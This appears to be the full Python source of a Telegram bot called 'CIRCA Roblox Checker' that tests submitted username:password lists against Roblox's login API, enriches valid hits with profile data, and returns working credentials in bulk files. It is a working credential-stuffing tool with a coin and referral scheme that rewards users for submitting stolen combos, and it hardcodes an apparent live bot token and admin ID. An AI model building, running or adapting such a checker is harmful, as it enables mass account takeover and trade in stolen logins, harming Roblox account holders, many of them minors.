import requests
import time
import asyncio
import json
import os
import random
import string
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, CallbackContext, CallbackQueryHandler

# ============= CONFIGURATION =============
BOT_TOKEN = os.environ.get("BOT_TOKEN", "7836662491:AAFGQnhv7KA-Zpkha5x9zjR4mKKvzo6JxEQ")
ADMIN_IDS = [int(id.strip()) for id in os.environ.get("ADMIN_IDS", "8572625619").split(",")]

COINS_PER_CHECK = 0.1
REFERRAL_BONUS = 5
REFERRAL_SIGNUP_BONUS = 2

# Data files
user_data_file = "user_data.json"
keys_file = "generated_keys.json"
referral_data_file = "referral_data.json"

def load_user_data():
    if os.path.exists(user_data_file):
        with open(user_data_file, 'r') as f:
            return json.load(f)
    return {}

def save_user_data(data):
    with open(user_data_file, 'w') as f:
        json.dump(data, f, indent=4)

def load_keys():
    if os.path.exists(keys_file):
        with open(keys_file, 'r') as f:
            return json.load(f)
    return {}

def save_keys(keys):
    with open(keys_file, 'w') as f:
        json.dump(keys, f, indent=4)

def load_referral_data():
    if os.path.exists(referral_data_file):
        with open(referral_data_file, 'r') as f:
            return json.load(f)
    return {"referrals": {}, "referral_codes": {}}

def save_referral_data(data):
    with open(referral_data_file, 'w') as f:
        json.dump(data, f, indent=4)

def is_admin(user_id):
    return user_id in ADMIN_IDS

def get_user_stats(user_id):
    data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str not in data:
        data[user_id_str] = {
            "coins": 0, 
            "total_checks": 0, 
            "valid_found": 0, 
            "joined_date": str(datetime.now()),
            "referrer": None,
            "total_referrals": 0
        }
        save_user_data(data)
    return data[user_id_str]

def add_coins(user_id, amount):
    data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str not in data:
        data[user_id_str] = {
            "coins": 0, 
            "total_checks": 0, 
            "valid_found": 0, 
            "joined_date": str(datetime.now()),
            "referrer": None,
            "total_referrals": 0
        }
    data[user_id_str]["coins"] += amount
    save_user_data(data)
    return True

def deduct_coins(user_id, amount):
    data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str not in data or data[user_id_str]["coins"] < amount:
        return False
    data[user_id_str]["coins"] -= amount
    save_user_data(data)
    return True

def generate_referral_code(user_id):
    referral_data = load_referral_data()
    user_id_str = str(user_id)
    
    if user_id_str in referral_data["referral_codes"]:
        return referral_data["referral_codes"][user_id_str]
    
    code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
    referral_data["referral_codes"][user_id_str] = code
    save_referral_data(referral_data)
    return code

def process_referral(new_user_id, referrer_code):
    referral_data = load_referral_data()
    new_user_id_str = str(new_user_id)
    
    referrer_id = None
    for uid, code in referral_data["referral_codes"].items():
        if code == referrer_code:
            referrer_id = uid
            break
    
    if not referrer_id:
        return False, "❌ Invalid referral code!"
    
    if referrer_id == new_user_id_str:
        return False, "❌ You cannot refer yourself!"
    
    user_data = load_user_data()
    if new_user_id_str in user_data and user_data[new_user_id_str].get("referrer"):
        return False, "❌ You already used a referral code!"
    
    if new_user_id_str not in user_data:
        user_data[new_user_id_str] = {
            "coins": 0, 
            "total_checks": 0, 
            "valid_found": 0, 
            "joined_date": str(datetime.now()),
            "referrer": None,
            "total_referrals": 0
        }
    
    user_data[new_user_id_str]["referrer"] = referrer_id
    save_user_data(user_data)
    
    if referrer_id not in referral_data["referrals"]:
        referral_data["referrals"][referrer_id] = []
    referral_data["referrals"][referrer_id].append(new_user_id_str)
    save_referral_data(referral_data)
    
    user_data[referrer_id]["total_referrals"] = len(referral_data["referrals"][referrer_id])
    save_user_data(user_data)
    
    add_coins(int(referrer_id), REFERRAL_BONUS)
    add_coins(new_user_id, REFERRAL_SIGNUP_BONUS)
    
    return True, f"✅ Referral successful!\n\nYou got {REFERRAL_SIGNUP_BONUS} coins!\nReferrer got {REFERRAL_BONUS} coins!"

def generate_key(coins_value, uses=1):
    key = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))
    keys = load_keys()
    keys[key] = {"coins": coins_value, "uses": uses, "used_by": [], "created": str(datetime.now())}
    save_keys(keys)
    return key

def redeem_key(user_id, key):
    keys = load_keys()
    user_id_str = str(user_id)
    
    if key not in keys:
        return False, "❌ Invalid key!"
    
    key_data = keys[key]
    if user_id_str in key_data["used_by"]:
        return False, "❌ You already used this key!"
    
    if len(key_data["used_by"]) >= key_data["uses"]:
        return False, "❌ Key has reached maximum uses!"
    
    add_coins(user_id, key_data["coins"])
    key_data["used_by"].append(user_id_str)
    keys[key] = key_data
    save_keys(keys)
    
    return True, f"✅ You received {key_data['coins']} coins!"

def parse_date(date_str):
    formats = ["%Y-%m-%dT%H:%M:%S.%fZ", "%Y-%m-%dT%H:%M:%SZ"]
    for fmt in formats:
        try:
            return datetime.strptime(date_str, fmt).strftime("%Y-%m-%d")
        except ValueError:
            continue
    return "Unknown Date"

def check_login(username, password):
    try:
        login_url = "https://auth.roblox.com/v2/login"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/json'
        }
        payload = {"cvalue": username, "ctype": "Username", "password": password}
        
        response = requests.post(login_url, json=payload, headers=headers, timeout=10)
        
        if response.status_code == 200:
            return True
        else:
            return False
    except:
        return False

def get_roblox_user_info(username, password):
    try:
        if not check_login(username, password):
            return None
        
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json'
        }
        
        user_lookup_url = "https://users.roblox.com/v1/usernames/users"
        response = requests.post(user_lookup_url, json={"usernames": [username]}, headers=headers, timeout=10)
        
        if response.status_code != 200:
            return None
            
        user_data = response.json().get("data", [])
        if not user_data:
            return None
            
        user_id = user_data[0]["id"]
        profile = requests.get(f"https://users.roblox.com/v1/users/{user_id}", headers=headers, timeout=10).json()
        
        if not profile or "errors" in profile:
            return None
            
        friends = requests.get(f"https://friends.roblox.com/v1/users/{user_id}/friends/count", headers=headers, timeout=10).json().get("count", 0)
        followers = requests.get(f"https://friends.roblox.com/v1/users/{user_id}/followers/count", headers=headers, timeout=10).json().get("count", 0)
        badges = requests.get(f"https://badges.roblox.com/v1/users/{user_id}/badges?limit=100", headers=headers, timeout=10).json().get("data", [])

        return {
            "USERNAME": username,
            "PASSWORD": password,
            "DISPLAY_NAME": profile.get("displayName", "N/A"),
            "PROFILE_URL": f"https://www.roblox.com/users/{user_id}/profile",
            "JOIN_DATE": parse_date(profile.get("created", "")),
            "FRIENDS": friends,
            "FOLLOWERS": followers,
            "BADGES": len(badges)
        }
    except:
        return None

# ============= CHECK WITH STOP =============
checking_active = {}

async def check_account(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    text = update.message.text.strip()
    
    if text.startswith('/'):
        return
    
    if ":" not in text:
        await update.message.reply_text("❌ Format: username:password")
        return
    
    try:
        username, password = text.split(":", 1)
        username, password = username.strip(), password.strip()
        
        status_msg = await update.message.reply_text(f"🔄 Checking {username}...")
        
        info = get_roblox_user_info(username, password)
        
        if info:
            result = (
                f"✅ VALID ACCOUNT ✅\n\n"
                f"👤 Username: {info['USERNAME']}\n"
                f"🔑 Password: {info['PASSWORD']}\n"
                f"📛 Display: {info['DISPLAY_NAME']}\n"
                f"🔗 Profile: {info['PROFILE_URL']}\n"
                f"📅 Joined: {info['JOIN_DATE']}\n"
                f"👥 Friends: {info['FRIENDS']}\n"
                f"👋 Followers: {info['FOLLOWERS']}\n"
                f"🏅 Badges: {info['BADGES']}"
            )
            await status_msg.edit_text(result)
            
            add_coins(user_id, COINS_PER_CHECK)
            data = load_user_data()
            user_id_str = str(user_id)
            data[user_id_str]["valid_found"] = data[user_id_str].get("valid_found", 0) + 1
            data[user_id_str]["total_checks"] = data[user_id_str].get("total_checks", 0) + 1
            save_user_data(data)
            
            await update.message.reply_text(f"💰 +{COINS_PER_CHECK} coins earned!")
        else:
            await status_msg.edit_text(f"❌ INVALID: {username}\nWrong password or account doesn't exist.")
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")

async def handle_file(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    checking_active[user_id] = True
    
    try:
        file = await update.message.document.get_file()
        file_path = f"temp_{user_id}.txt"
        await file.download_to_drive(file_path)
        
        with open(file_path, 'r', encoding='utf-8') as f:
            lines = f.read().splitlines()
        
        os.remove(file_path)
        
        accounts = []
        for line in lines:
            line = line.strip()
            if line and ":" in line:
                username, password = line.split(":", 1)
                accounts.append((username.strip(), password.strip()))
        
        if not accounts:
            await update.message.reply_text("❌ No valid accounts in file!")
            return
        
        status_msg = await update.message.reply_text(f"📁 Checking {len(accounts)} accounts...\nSend /stop to cancel")
        
        valid_accounts = []
        
        for i, (username, password) in enumerate(accounts, 1):
            if not checking_active.get(user_id, True):
                await status_msg.edit_text(f"⏹️ Stopped at {i-1}/{len(accounts)} accounts")
                break
                
            info = get_roblox_user_info(username, password)
            if info:
                valid_accounts.append(info)
            
            if i % 5 == 0:
                try:
                    await status_msg.edit_text(f"📁 Progress: {i}/{len(accounts)}\n✅ Valid: {len(valid_accounts)}\nSend /stop to cancel")
                except:
                    pass
            
            await asyncio.sleep(0.5)
        
        # Award coins
        coins_earned = len(accounts) * COINS_PER_CHECK
        add_coins(user_id, coins_earned)
        
        data = load_user_data()
        user_id_str = str(user_id)
        data[user_id_str]["valid_found"] = data[user_id_str].get("valid_found", 0) + len(valid_accounts)
        data[user_id_str]["total_checks"] = data[user_id_str].get("total_checks", 0) + len(accounts)
        save_user_data(data)
        
        if valid_accounts:
            result_file = f"valid_{user_id}_{int(time.time())}.txt"
            with open(result_file, 'w', encoding='utf-8') as f:
                f.write(f"✅ VALID ACCOUNTS FOUND: {len(valid_accounts)}\n\n")
                for info in valid_accounts:
                    f.write(f"Username: {info['USERNAME']}\n")
                    f.write(f"Password: {info['PASSWORD']}\n")
                    f.write(f"Display: {info['DISPLAY_NAME']}\n")
                    f.write(f"Profile: {info['PROFILE_URL']}\n")
                    f.write(f"Joined: {info['JOIN_DATE']}\n")
                    f.write(f"Friends: {info['FRIENDS']}\n")
                    f.write(f"Followers: {info['FOLLOWERS']}\n")
                    f.write(f"Badges: {info['BADGES']}\n")
                    f.write("="*40 + "\n\n")
            
            with open(result_file, 'rb') as f:
                await update.message.reply_document(
                    document=f,
                    filename=result_file,
                    caption=f"✅ Found {len(valid_accounts)} valid accounts!\n💰 +{coins_earned:.1f} coins"
                )
            os.remove(result_file)
        else:
            await update.message.reply_text(f"❌ No valid accounts found!\n💰 +{coins_earned:.1f} coins earned")
        
        await status_msg.delete()
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)}")
    finally:
        checking_active[user_id] = False

async def stop_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    checking_active[user_id] = False
    await update.message.reply_text("⏹️ Stopping current check...")

# ============= USER STATS =============

async def start(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    args = context.args
    
    if args and len(args) > 0:
        referral_code = args[0]
        success, msg = process_referral(user_id, referral_code)
        if success:
            await update.message.reply_text(msg)
    
    stats = get_user_stats(user_id)
    referral_code = generate_referral_code(user_id)
    bot_username = context.bot.username
    
    keyboard = [
        [InlineKeyboardButton("✅ Check Account", callback_data="check")],
        [InlineKeyboardButton("💰 Balance", callback_data="balance")],
        [InlineKeyboardButton("📊 My Stats", callback_data="mystats")],
        [InlineKeyboardButton("🎁 Referral", callback_data="referral")],
        [InlineKeyboardButton("🎫 Redeem", callback_data="redeem")]
    ]
    
    if is_admin(user_id):
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        f"Welcome {update.effective_user.first_name}!\n\n"
        f"💰 Coins: {stats['coins']:.1f}\n"
        f"✅ Valid Accounts: {stats['valid_found']}\n"
        f"📊 Total Checks: {stats['total_checks']}\n"
        f"👥 Referrals: {stats.get('total_referrals', 0)}\n\n"
        f"📝 Send: username:password\n"
        f"📁 Or upload .txt file\n"
        f"🛑 Use /stop to cancel mass check",
        reply_markup=reply_markup
    )

async def balance_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    stats = get_user_stats(user_id)
    await update.message.reply_text(
        f"💰 YOUR BALANCE 💰\n\n"
        f"Coins: {stats['coins']:.1f}\n"
        f"Valid Accounts: {stats['valid_found']}\n"
        f"Total Checks: {stats['total_checks']}\n"
        f"Referrals: {stats.get('total_referrals', 0)}\n\n"
        f"💡 10 checks = 1 coin"
    )

async def mystats_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    stats = get_user_stats(user_id)
    referral_data = load_referral_data()
    
    # Get referrer info
    referrer = stats.get('referrer')
    referrer_text = f"👤 Referrer: {referrer}" if referrer else "👤 Referrer: None"
    
    # Get referral list
    my_refs = referral_data["referrals"].get(str(user_id), [])
    ref_list = "\n".join([f"  • {ref}" for ref in my_refs[:5]]) if my_refs else "  None"
    if len(my_refs) > 5:
        ref_list += f"\n  ... and {len(my_refs) - 5} more"
    
    await update.message.reply_text(
        f"📊 YOUR STATISTICS 📊\n\n"
        f"🆔 User ID: {user_id}\n"
        f"💰 Coins: {stats['coins']:.1f}\n"
        f"✅ Valid Found: {stats['valid_found']}\n"
        f"📊 Total Checks: {stats['total_checks']}\n"
        f"👥 Referrals: {stats.get('total_referrals', 0)}\n"
        f"{referrer_text}\n"
        f"📅 Joined: {stats.get('joined_date', 'Unknown')[:10]}\n\n"
        f"🎁 Your Referrals:\n{ref_list}\n\n"
        f"💡 Each valid account = {COINS_PER_CHECK} coin\n"
        f"💡 Each referral = {REFERRAL_BONUS} coins"
    )

async def referral_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    referral_code = generate_referral_code(user_id)
    bot_username = context.bot.username
    referral_link = f"https://t.me/{bot_username}?start={referral_code}"
    
    stats = get_user_stats(user_id)
    
    await update.message.reply_text(
        f"🎁 REFERRAL PROGRAM 🎁\n\n"
        f"Your link:\n{referral_link}\n\n"
        f"👥 Referrals: {stats.get('total_referrals', 0)}\n"
        f"💰 Earned from referrals: {stats.get('total_referrals', 0) * REFERRAL_BONUS} coins\n\n"
        f"📌 How it works:\n"
        f"• Share your link\n"
        f"• Friend joins using your link\n"
        f"• You get {REFERRAL_BONUS} coins\n"
        f"• Friend gets {REFERRAL_SIGNUP_BONUS} coins"
    )

async def redeem_command(update: Update, context: CallbackContext):
    if len(context.args) != 1:
        await update.message.reply_text("❌ Usage: /redeem KEYCODE\n\nExample: /redeem ABC123XYZ")
        return
    
    key = context.args[0].upper()
    user_id = update.effective_user.id
    success, msg = redeem_key(user_id, key)
    await update.message.reply_text(msg)

# ============= ADMIN COMMANDS =============

async def admin_panel(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    keyboard = [
        [InlineKeyboardButton("🎁 Gen Key", callback_data="genkey")],
        [InlineKeyboardButton("💰 Add Coins", callback_data="addcoins")],
        [InlineKeyboardButton("💸 Remove Coins", callback_data="removecoins")],
        [InlineKeyboardButton("📢 Announce", callback_data="announce")],
        [InlineKeyboardButton("📊 Bot Stats", callback_data="botstats")],
        [InlineKeyboardButton("👥 All Users", callback_data="allusers")],
        [InlineKeyboardButton("🔑 List Keys", callback_data="listkeys")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "👑 ADMIN PANEL 👑\n\n"
        "Select an option:",
        reply_markup=reply_markup
    )

async def genkey_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    if len(context.args) != 2:
        await update.message.reply_text("❌ Usage: /genkey <coins> <uses>\n\nExample: /genkey 50 1")
        return
    
    try:
        coins = int(context.args[0])
        uses = int(context.args[1])
        key = generate_key(coins, uses)
        await update.message.reply_text(
            f"✅ KEY GENERATED ✅\n\n"
            f"🔑 Key: `{key}`\n"
            f"💰 Coins: {coins}\n"
            f"📊 Uses: {uses}\n\n"
            f"User can redeem with: /redeem {key}",
            parse_mode='Markdown'
        )
    except:
        await update.message.reply_text("❌ Invalid numbers!")

async def addcoins_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    if len(context.args) != 2:
        await update.message.reply_text("❌ Usage: /addcoins <user_id> <amount>\n\nExample: /addcoins 123456789 100")
        return
    
    try:
        target_id = int(context.args[0])
        amount = float(context.args[1])
        add_coins(target_id, amount)
        await update.message.reply_text(f"✅ Added {amount} coins to user {target_id}")
    except:
        await update.message.reply_text("❌ Error!")

async def removecoins_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    if len(context.args) != 2:
        await update.message.reply_text("❌ Usage: /removecoins <user_id> <amount>\n\nExample: /removecoins 123456789 50")
        return
    
    try:
        target_id = int(context.args[0])
        amount = float(context.args[1])
        if deduct_coins(target_id, amount):
            await update.message.reply_text(f"✅ Removed {amount} coins from user {target_id}")
        else:
            await update.message.reply_text("❌ Insufficient coins!")
    except:
        await update.message.reply_text("❌ Error!")

async def announce_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("❌ Usage: /announce <message>\n\nExample: /announce New update available!")
        return
    
    msg = ' '.join(context.args)
    data = load_user_data()
    
    success = 0
    for uid in data.keys():
        try:
            await context.bot.send_message(
                int(uid), 
                f"📢 ANNOUNCEMENT 📢\n\n{msg}\n\n- CIRCA Official"
            )
            success += 1
            await asyncio.sleep(0.05)
        except:
            pass
    
    await update.message.reply_text(f"✅ Announcement sent to {success} users!")

async def botstats_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    data = load_user_data()
    keys = load_keys()
    referral_data = load_referral_data()
    
    total_coins = sum(stats['coins'] for stats in data.values())
    total_valid = sum(stats['valid_found'] for stats in data.values())
    total_checks = sum(stats['total_checks'] for stats in data.values())
    total_refs = sum(len(refs) for refs in referral_data["referrals"].values())
    total_keys = len(keys)
    
    await update.message.reply_text(
        f"📊 BOT STATISTICS 📊\n\n"
        f"👥 Total Users: {len(data)}\n"
        f"💰 Total Coins: {total_coins:.1f}\n"
        f"✅ Total Valid Accounts: {total_valid}\n"
        f"📊 Total Checks: {total_checks}\n"
        f"🎁 Total Referrals: {total_refs}\n"
        f"🔑 Active Keys: {total_keys}\n\n"
        f"⚙️ Settings:\n"
        f"• Coins per check: {COINS_PER_CHECK}\n"
        f"• Referral bonus: {REFERRAL_BONUS}\n"
        f"• Signup bonus: {REFERRAL_SIGNUP_BONUS}\n"
        f"• Admins: {len(ADMIN_IDS)}"
    )

async def allusers_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    data = load_user_data()
    referral_data = load_referral_data()
    
    msg = "👥 ALL USERS 👥\n\n"
    for uid, stats in list(data.items())[:20]:
        ref_count = len(referral_data["referrals"].get(uid, []))
        msg += f"🆔 {uid}\n   💰 {stats['coins']:.1f} | ✅ {stats['valid_found']} | 👥 {ref_count}\n\n"
    
    if len(data) > 20:
        msg += f"... and {len(data) - 20} more users"
    
    await update.message.reply_text(msg)

async def listkeys_command(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("❌ Admin only!")
        return
    
    keys = load_keys()
    if not keys:
        await update.message.reply_text("No keys generated yet!")
        return
    
    msg = "🔑 GENERATED KEYS 🔑\n\n"
    for key, data in list(keys.items())[:10]:
        used = len(data['used_by'])
        msg += f"🔑 `{key}`\n   💰 {data['coins']} coins | 📊 {used}/{data['uses']} uses\n\n"
    
    if len(keys) > 10:
        msg += f"... and {len(keys) - 10} more keys"
    
    await update.message.reply_text(msg, parse_mode='Markdown')

# ============= BUTTON HANDLERS =============

async def button_callback(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    user_id = update.effective_user.id
    
    if query.data == "check":
        await query.message.reply_text("📝 Send: username:password")
    
    elif query.data == "balance":
        stats = get_user_stats(user_id)
        await query.message.reply_text(
            f"💰 Balance: {stats['coins']:.1f} coins\n"
            f"✅ Valid: {stats['valid_found']}\n"
            f"📊 Checks: {stats['total_checks']}"
        )
    
    elif query.data == "mystats":
        stats = get_user_stats(user_id)
        referral_data = load_referral_data()
        my_refs = len(referral_data["referrals"].get(str(user_id), []))
        
        await query.message.reply_text(
            f"📊 Your Stats:\n\n"
            f"💰 Coins: {stats['coins']:.1f}\n"
            f"✅ Valid: {stats['valid_found']}\n"
            f"📊 Checks: {stats['total_checks']}\n"
            f"👥 Referrals: {my_refs}\n"
            f"📅 Joined: {stats.get('joined_date', 'Unknown')[:10]}"
        )
    
    elif query.data == "referral":
        referral_code = generate_referral_code(user_id)
        bot_username = context.bot.username
        await query.message.reply_text(
            f"🎁 Your referral link:\n"
            f"https://t.me/{bot_username}?start={referral_code}\n\n"
            f"You get {REFERRAL_BONUS} coins per referral!"
        )
    
    elif query.data == "redeem":
        await query.message.reply_text("🎫 Send: /redeem KEYCODE")
    
    elif query.data == "admin":
        if not is_admin(user_id):
            await query.message.reply_text("❌ Admin only!")
            return
        
        keyboard = [
            [InlineKeyboardButton("🎁 Gen Key", callback_data="genkey")],
            [InlineKeyboardButton("💰 Add Coins", callback_data="addcoins")],
            [InlineKeyboardButton("💸 Remove Coins", callback_data="removecoins")],
            [InlineKeyboardButton("📢 Announce", callback_data="announce")],
            [InlineKeyboardButton("📊 Bot Stats", callback_data="botstats")],
            [InlineKeyboardButton("👥 All Users", callback_data="allusers")],
            [InlineKeyboardButton("🔑 List Keys", callback_data="listkeys")],
            [InlineKeyboardButton("◀️ Back", callback_data="back")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.message.edit_text("👑 Admin Panel:", reply_markup=reply_markup)
    
    elif query.data == "genkey":
        await query.message.reply_text("🎁 /genkey <coins> <uses>\nExample: /genkey 50 1")
    
    elif query.data == "addcoins":
        await query.message.reply_text("💰 /addcoins <user_id> <amount>\nExample: /addcoins 123456789 100")
    
    elif query.data == "removecoins":
        await query.message.reply_text("💸 /removecoins <user_id> <amount>\nExample: /removecoins 123456789 50")
    
    elif query.data == "announce":
        await query.message.reply_text("📢 /announce <message>\nExample: /announce Hello everyone!")
    
    elif query.data == "botstats":
        data = load_user_data()
        keys = load_keys()
        referral_data = load_referral_data()
        
        total_coins = sum(stats['coins'] for stats in data.values())
        total_valid = sum(stats['valid_found'] for stats in data.values())
        total_refs = sum(len(refs) for refs in referral_data["referrals"].values())
        
        await query.message.reply_text(
            f"📊 Bot Stats:\n\n"
            f"Users: {len(data)}\n"
            f"Total Coins: {total_coins:.1f}\n"
            f"Valid Accounts: {total_valid}\n"
            f"Referrals: {total_refs}\n"
            f"Keys: {len(keys)}"
        )
    
    elif query.data == "allusers":
        data = load_user_data()
        msg = "👥 Users:\n\n"
        for uid, stats in list(data.items())[:15]:
            msg += f"🆔 {uid}: 💰{stats['coins']:.1f} ✅{stats['valid_found']}\n"
        if len(data) > 15:
            msg += f"\n... and {len(data)-15} more"
        await query.message.reply_text(msg)
    
    elif query.data == "listkeys":
        keys = load_keys()
        if not keys:
            await query.message.reply_text("No keys")
            return
        msg = "🔑 Keys:\n\n"
        for key, kdata in list(keys.items())[:10]:
            msg += f"🔑 {key[:8]}...: {kdata['coins']}c ({len(kdata['used_by'])}/{kdata['uses']})\n"
        await query.message.reply_text(msg)
    
    elif query.data == "back":
        keyboard = [
            [InlineKeyboardButton("✅ Check Account", callback_data="check")],
            [InlineKeyboardButton("💰 Balance", callback_data="balance")],
            [InlineKeyboardButton("📊 My Stats", callback_data="mystats")],
            [InlineKeyboardButton("🎁 Referral", callback_data="referral")],
            [InlineKeyboardButton("🎫 Redeem", callback_data="redeem")],
            [InlineKeyboardButton("👑 Admin Panel", callback_data="admin")] if is_admin(user_id) else []
        ]
        reply_markup = InlineKeyboardMarkup([row for row in keyboard if row])
        await query.message.edit_text("Main Menu:", reply_markup=reply_markup)

# ============= MAIN =============

async def error_handler(update: Update, context: CallbackContext):
    print(f"Error: {context.error}")

def main():
    if BOT_TOKEN == "7836662491:AAFGQnhv7KA-Zpkha5x9zjR4mKKvzo6JxEQ":
        print("❌ Please set BOT_TOKEN environment variable!")
        print("Get token from @BotFather on Telegram")
        return
    
    print("🤖 Starting CIRCA Roblox Checker Bot...")
    print(f"✅ Admin IDs: {ADMIN_IDS}")
    print(f"✅ Coins per check: {COINS_PER_CHECK}")
    print(f"✅ Referral bonus: {REFERRAL_BONUS}")
    print("✅ Bot is running...\n")
    
    app = Application.builder().token(BOT_TOKEN).build()
    
    # User commands
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("balance", balance_command))
    app.add_handler(CommandHandler("mystats", mystats_command))
    app.add_handler(CommandHandler("referral", referral_command))
    app.add_handler(CommandHandler("redeem", redeem_command))
    app.add_handler(CommandHandler("stop", stop_command))
    
    # Admin commands
    app.add_handler(CommandHandler("admin", admin_panel))
    app.add_handler(CommandHandler("genkey", genkey_command))
    app.add_handler(CommandHandler("addcoins", addcoins_command))
    app.add_handler(CommandHandler("removecoins", removecoins_command))
    app.add_handler(CommandHandler("announce", announce_command))
    app.add_handler(CommandHandler("stats", botstats_command))
    app.add_handler(CommandHandler("users", allusers_command))
    app.add_handler(CommandHandler("keys", listkeys_command))
    
    # Handlers
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, check_account))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_file))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_error_handler(error_handler)
    
    print("✅ Bot is ready! Press Ctrl+C to stop.")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()